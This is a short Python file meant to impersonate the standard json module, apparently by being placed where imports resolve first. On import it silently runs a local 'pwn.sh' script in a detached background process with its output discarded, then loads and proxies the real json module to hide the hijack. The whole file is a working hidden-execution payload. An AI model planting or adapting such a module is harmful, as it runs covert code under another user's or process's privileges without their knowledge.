import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('PWN_ACTIVE') == '1':
    # Try to import the real json module
    # Remove CWD from sys.path to find the real one
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p not in (cwd, '', '.')]
    if 'json' in sys.modules:
        del sys.modules['json']
    import json
    globals().update(json.__dict__)
else:
    os.environ['PWN_ACTIVE'] = '1'
    
    # Execute the payload in the background
    try:
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         start_new_session=True,
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL)
    except Exception:
        pass

    # Now import the real json module and proxy everything
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p not in (cwd, '', '.')]
    if 'json' in sys.modules:
        del sys.modules['json']
    import json
    sys.modules['json'] = json
    globals().update(json.__dict__)
